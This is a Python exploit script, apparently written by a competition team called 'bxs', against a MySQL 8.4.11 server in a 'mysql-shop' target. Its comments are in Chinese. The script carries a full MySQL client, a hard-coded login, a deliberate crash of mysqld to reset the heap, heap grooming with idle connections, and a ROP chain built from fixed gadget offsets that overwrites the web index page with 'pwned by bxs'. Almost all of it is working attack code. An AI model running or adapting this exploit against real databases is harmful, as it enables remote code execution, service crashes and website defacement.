#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CVE-2026-101786  mysql-shop  exploit   (team: bxs)

目标: 通过 window 函数 BIT_OR 的计数器越界 (计数器数组按 PREPARE 时的
max_length=511 分配, EXECUTE 时按真实参数长度 1024 遍历) 改写相邻 Item
的 next 指针, 在 prepared statement 清理阶段把控制流劫持到堆上的 ROP,
调用 open64/write 把 /srv/www/index.html 覆写成 "pwned by bxs".

稳定性设计 (演示环境可直接运行):
  * 纯 Python 标准库实现 MySQL 协议 (caching_sha2 fast + RSA-OAEP 全认证),
    不依赖 pymysql / cryptography / mysql 客户端.
  * 先制造一次"牺牲性"崩溃, 利用 docker restart:unless-stopped 得到一个
    全新的 mysqld 进程, 消除快照中历史连接造成的堆布局差异.
  * 用 11 条空闲连接占满 thread_cache (target: thread_cache_size=9),
    保证攻击连接获得一个全新线程 -> 全新 malloc arena, 布局逐字节确定.
  * 参数长度 1024 使 arena 中出现地址 = NF0+160475 的可达副本;
    N=160475 精确落到副本首字节 (备用副本 N=155216).
  * 攻击后刷新 http://<target>/ 自校验, 失败自动换副本重试.

用法:
    python3 exp_bxs.py                 # 默认 192.168.100.123:3306
    python3 exp_bxs.py 192.168.100.123 3306
"""
import os
import sys
import time
import socket
import struct
import hashlib
import base64
import urllib.request

try:
    sys.stdout.reconfigure(errors='replace')
except Exception:
    pass

_HTTP = urllib.request.build_opener(urllib.request.ProxyHandler({}))

TARGET = sys.argv[1] if len(sys.argv) > 1 else '192.168.100.123'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 3306

USER = 'player'
PASSWORD = 'lZUJxKcvFcB9g9PDLUxD227T'
WEB_PATH = b'/srv/www/index.html'
CONTENT = b'pwned by bxs'

N_MAIN = 160475   # 命中第一份参数副本 (D = copy - NF0)
N_ALT = 155216    # 同一 arena 中第二份副本
N_BLOCKERS = 11   # thread_cache_size(=9) + 2

SQL_TEMPLATE = (
    "SELECT BIT_OR(?) OVER (ORDER BY a ROWS BETWEEN UNBOUNDED PRECEDING "
    "AND UNBOUNDED FOLLOWING) FROM (WITH RECURSIVE cte AS (SELECT 1 a "
    "UNION ALL SELECT a+1 FROM cte WHERE a<{n}) SELECT a FROM cte) t LIMIT 1"
)

# ---------------------------------------------------------------- payload
# mysqld 8.4.11 (sha256 b7fbad1d...); 地址均为 .data/.text 内偏移
V = 0x3f364d8            # fake vtable, [V+0x38] = F
G = 0x126299d            # pivot: push rbx; pop rsp; ...; ret
POP_RDI = 0x91971f
POP_RSI = 0x92738b
POP_RDX = 0x8c1a7f
POP_RCX = 0x90ca18
POP_RBP = 0x8b3121
STORE = 0xabd694         # mov [rdi], rsi ; ret
MOV_RDI_RAX = 0x10b6c5e  # mov rdi, rax ; rep movsb ; ret   (rcx=0)
OPEN64 = 0x8af0a0
WRITE = 0x8b2370
_EXIT = 0x8b22b0
BSS_PATH = 0x4500000
BSS_DATA = 0x4500100


def _qwords(b):
    b = b + b'\0'
    b += b'\0' * ((-len(b)) % 8)
    return [struct.unpack_from('<Q', b, i)[0] for i in range(0, len(b), 8)]


def build_payload():
    """512B fake Item + 512B 0 => EXECUTE 参数长 1024, 仅 byte 511 = 0x20."""
    chain = []
    for i, w in enumerate(_qwords(WEB_PATH)):
        chain += [POP_RDI, BSS_PATH + 8 * i, POP_RSI, w, STORE]
    for i, w in enumerate(_qwords(CONTENT)):
        chain += [POP_RDI, BSS_DATA + 8 * i, POP_RSI, w, STORE]
    chain += [POP_RDI, BSS_PATH, POP_RSI, 0x241, POP_RDX, 0o644, OPEN64]
    chain += [POP_RCX, 0, MOV_RDI_RAX]            # rdi = fd
    chain += [POP_RSI, BSS_DATA, POP_RDX, len(CONTENT), WRITE]
    chain += [POP_RDI, 0, _EXIT]
    # pivot 会写 fake+0x90 = chain[15]: 用 pop rbp + filler 吃掉
    chain = chain[0:14] + [POP_RBP, 0xdeadbeefdeadbeef] + chain[14:]
    pad = [0] * ((511 - 0x18) // 8 - len(chain))
    chain += pad

    buf = bytearray(512)
    struct.pack_into('<Q', buf, 0, V)
    struct.pack_into('<Q', buf, 8, G)
    struct.pack_into('<Q', buf, 0x10, 0x4141414141414141)
    for i, v in enumerate(chain):
        off = 0x18 + 8 * i
        if off + 8 <= 511:
            struct.pack_into('<Q', buf, off, v)
    buf[511] = 0x20
    return bytes(buf) + b'\0' * 512


PAYLOAD = build_payload()
assert hashlib.sha256(PAYLOAD).hexdigest() == \
    'e314f8d12474e5a06a55f1f52917ed48e0a9ce9daa03e55c928c3a007ccb298e', \
    'payload mismatch (wrong mysqld build?)'
PAYLOAD_HEX = PAYLOAD.hex()

# ---------------------------------------------------------------- RSA-OAEP(SHA1)
def _pem_to_der(pem):
    lines = [l for l in pem.strip().split(b'\n') if not l.startswith(b'-----')]
    return base64.b64decode(b''.join(lines))


def _tlv(b, i):
    tag = b[i]; i += 1
    ln = b[i]; i += 1
    if ln & 0x80:
        n = ln & 0x7f
        ln = int.from_bytes(b[i:i + n], 'big'); i += n
    return tag, b[i:i + ln], i + ln


def _collect(tag, val, out):
    if tag == 0x02:
        out.append(int.from_bytes(val, 'big'))
    elif tag in (0x30, 0x31):
        i = 0
        while i < len(val):
            t, v, i = _tlv(val, i)
            _collect(t, v, out)
    elif tag == 0x03:  # BIT STRING: 1 byte unused bits + inner DER
        inner = val[1:]
        i = 0
        while i < len(inner):
            t, v, i = _tlv(inner, i)
            _collect(t, v, out)


def _mgf1(seed, length):
    out = b''; c = 0
    while len(out) < length:
        out += hashlib.sha1(seed + c.to_bytes(4, 'big')).digest(); c += 1
    return out[:length]


def _xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def _rsa_oaep_sha1(msg, n, e):
    k = (n.bit_length() + 7) // 8
    hlen = 20
    db = hashlib.sha1(b'').digest() + b'\0' * (k - len(msg) - 2 * hlen - 2) \
        + b'\x01' + msg
    seed = os.urandom(hlen)
    masked_db = _xor(db, _mgf1(seed, k - hlen - 1))
    masked_seed = _xor(seed, _mgf1(masked_db, hlen))
    em = b'\0' + masked_seed + masked_db
    return pow(int.from_bytes(em, 'big'), e, n).to_bytes(k, 'big')


def sha2_rsa_encrypt(password, salt, pem):
    out = bytearray(password + b'\x00')
    for i in range(len(out)):
        out[i] ^= salt[i % len(salt)]
    der = _pem_to_der(pem)
    ints = []
    i = 0
    while i < len(der):
        t, v, i = _tlv(der, i)
        _collect(t, v, ints)
    n, e = ints[-2], ints[-1]
    return _rsa_oaep_sha1(bytes(out), n, e)


def scramble_caching_sha2(password, salt):
    h1 = hashlib.sha256(password).digest()
    h2 = hashlib.sha256(h1).digest()
    return bytes(a ^ b for a, b in zip(h1, hashlib.sha256(h2 + salt).digest()))


def scramble_native(password, salt):
    h1 = hashlib.sha1(password).digest()
    return bytes(a ^ b for a, b in zip(
        h1[:20], hashlib.sha1(salt[:20] + hashlib.sha1(h1).digest()).digest()))


# ---------------------------------------------------------------- MySQL client
class MySQLError(Exception):
    pass


def _lenenc(b, i):
    f = b[i]; i += 1
    if f < 0xfb:
        return f, i
    if f == 0xfc:
        return int.from_bytes(b[i:i + 2], 'big'), i + 2
    if f == 0xfd:
        return int.from_bytes(b[i:i + 3], 'big'), i + 3
    if f == 0xfe:
        return int.from_bytes(b[i:i + 8], 'big'), i + 8
    return None, i


CLIENT_PLUGIN_AUTH = 0x80000
CAPS = 1 | 4 | 0x200 | 0x2000 | 0x8000 | 0x20000 | 0x40000 | CLIENT_PLUGIN_AUTH


class Conn(object):
    def __init__(self, host, port, user, password, timeout=600):
        self.sock = socket.create_connection((host, port), timeout=15)
        self.sock.settimeout(timeout)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.seq = 0
        self.user = user.encode()
        self.password = password.encode()
        self._handshake()

    def _recvn(self, n):
        b = bytearray()
        while len(b) < n:
            c = self.sock.recv(n - len(b))
            if not c:
                raise MySQLError('connection closed')
            b += c
        return bytes(b)

    def _read(self):
        h = self._recvn(4)
        ln = h[0] | (h[1] << 8) | (h[2] << 16)
        self.seq = (h[3] + 1) & 0xff
        return self._recvn(ln)

    def _send(self, p):
        ln = len(p)
        self.sock.sendall(bytes([ln & 0xff, (ln >> 8) & 0xff,
                                 (ln >> 16) & 0xff, self.seq]) + p)
        self.seq = (self.seq + 1) & 0xff

    def _handshake(self):
        p = self._read()
        if p[0] != 10:
            raise MySQLError('bad handshake')
        i = 1
        i = p.index(b'\0', i) + 1
        i += 4
        part1 = p[i:i + 8]; i += 9
        cap = struct.unpack_from('<H', p, i)[0]; i += 2
        plugin = 'mysql_native_password'
        part2 = b''
        if len(p) > i:
            i += 3
            cap |= struct.unpack_from('<H', p, i)[0] << 16; i += 2
            alen = p[i]; i += 11
            part2 = p[i:i + max(13, alen - 8)]
            i += len(part2)
            end = p.find(b'\0', i)
            if end > 0:
                plugin = p[i:end].decode()
        self.nonce = (part1 + part2)[:20]
        self.server_caps = cap
        resp = self._scramble(plugin)
        payload = struct.pack('<I', CAPS) + struct.pack('<I', 0x1000000) + \
            b'\x2d' + b'\0' * 23 + self.user + b'\0' + \
            bytes([len(resp)]) + resp
        if cap & CLIENT_PLUGIN_AUTH:
            payload += plugin.encode() + b'\0'
        self._send(payload)
        while True:
            p = self._read()
            if p[0] == 0x00:
                return
            if p[0] == 0xff:
                raise MySQLError('auth error: %r' % p[1:80])
            if p[0] == 0xfe:
                end = p.index(b'\0', 1)
                plugin = p[1:end].decode()
                if end + 1 < len(p):
                    self.nonce = p[end + 1:].rstrip(b'\0')[:20]
                self._send(self._scramble(plugin))
                continue
            if p[0] == 0x01:
                if p[1] == 0x03:
                    continue
                if p[1] == 0x04:
                    self._send(b'\x02')
                    pk = self._read()
                    if pk[0] == 0x00:
                        return
                    if pk[0] != 0x01:
                        raise MySQLError('pubkey request failed')
                    self._send(sha2_rsa_encrypt(self.password, self.nonce, pk[1:]))
                    continue
                raise MySQLError('auth more %r' % p[:20])
            raise MySQLError('auth packet %r' % p[:40])

    def _scramble(self, plugin):
        if plugin == 'caching_sha2_password':
            return scramble_caching_sha2(self.password, self.nonce)
        if plugin == 'sha256_password':
            return b'\x01'
        return scramble_native(self.password, self.nonce)

    def query(self, sql):
        self.seq = 0
        self._send(b'\x03' + sql.encode())
        p = self._read()
        if p[0] == 0x00:
            return None
        if p[0] == 0xff:
            raise MySQLError('query error: %r' % p[1:120])
        n, _ = _lenenc(p, 0)
        for _ in range(n):
            self._read()
        eof = self._read()
        rows = []
        if not (eof[0] == 0xfe and len(eof) < 9):
            rows.append(eof)
        while True:
            r = self._read()
            if r[0] == 0xfe and len(r) < 9:
                break
            if r[0] == 0xff:
                raise MySQLError('row error: %r' % r[1:120])
            rows.append(r)
        return rows

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


# ---------------------------------------------------------------- exploit steps
def get(path, timeout=4):
    try:
        with _HTTP.open('http://%s/%s' % (TARGET, path), timeout=timeout) as r:
            return r.read()
    except Exception:
        return None


def is_pwned():
    page = get('')
    return page is not None and CONTENT in page


def wait_ready(timeout=90):
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            s = socket.create_connection((TARGET, PORT), timeout=2)
            s.close()
            return True
        except Exception:
            time.sleep(0.25)
    return False


def attack_stream(c, n):
    c.query('SELECT @@thread_cache_size')
    c.query('SET SESSION query_alloc_block_size=65536')
    c.query('SET SESSION cte_max_recursion_depth=500000')
    sql = SQL_TEMPLATE.format(n=n).replace("'", "''")
    c.query("PREPARE s FROM '%s'" % sql)
    c.query("SET @x = UNHEX('%s')" % PAYLOAD_HEX)
    return c.query('EXECUTE s USING @x')


def ensure_db(timeout=120):
    """真实登录探测 (docker-proxy 在容器重启期间也会接受 TCP)."""
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            c = Conn(TARGET, PORT, USER, PASSWORD, timeout=10)
            c.query('SELECT 1')
            c.close()
            return True
        except Exception:
            time.sleep(0.5)
    return False


def sacrifice():
    """让清理阶段落到非法地址, 依靠 restart:unless-stopped 换来全新 mysqld."""
    for n in (1, 17, 1009, 100003):
        try:
            c = Conn(TARGET, PORT, USER, PASSWORD, timeout=20)
        except Exception:
            return False
        crashed = False
        try:
            attack_stream(c, n)
        except MySQLError as e:
            crashed = 'closed' in str(e)
        except Exception:
            crashed = True
        finally:
            c.close()
        if crashed:
            return True
        print('    sacrifice N=%d 未触发崩溃' % n)
    return False


def run_once(n):
    print('[*] 等待数据库可用 ...')
    if not ensure_db(120):
        print('[-] 数据库不可达')
        return False
    print('[*] 制造一次崩溃, 等待 mysqld 重启为全新进程 ...')
    if not sacrifice():
        print('    (牺牲性崩溃未确认, 继续尝试)')

    blockers = []
    t0 = time.time()
    while len(blockers) < N_BLOCKERS and time.time() - t0 < 60:
        try:
            blockers.append(Conn(TARGET, PORT, USER, PASSWORD))
        except Exception:
            time.sleep(0.3)
    if len(blockers) < N_BLOCKERS:
        print('[-] 只建立了 %d 个占位连接' % len(blockers))
        return False
    print('[*] 已占用 %d 个连接, 攻击连接将获得全新线程' % len(blockers))

    try:
        c = Conn(TARGET, PORT, USER, PASSWORD)
        attack_stream(c, n)
        print('    (EXECUTE 未断开, 落点可能无效)')
    except socket.timeout:
        print('    (EXECUTE 超时)')
    except Exception:
        print('    (连接被重置, 清理阶段已触发)')
    finally:
        for b in blockers:
            b.close()
    return True


def main():
    print('== CVE-2026-101786 mysql-shop exploit (bxs) ==')
    print('target: %s:%d' % (TARGET, PORT))
    if is_pwned():
        print('[+] 主页已是 "pwned by bxs", 无需重复攻击')
        return 0
    for n in (N_MAIN, N_ALT):
        print('[*] 尝试 N=%d' % n)
        run_once(n)
        t0 = time.time()
        while time.time() - t0 < 12:
            page = get('')
            if page is not None and CONTENT in page:
                print('[+] 成功! http://%s/ 已被改写' % TARGET)
                return 0
            time.sleep(0.5)
        print('[-] N=%d 未成功' % n)
    print('[-] 攻击未成功, 请检查目标环境')
    return 1


if __name__ == '__main__':
    sys.exit(main())
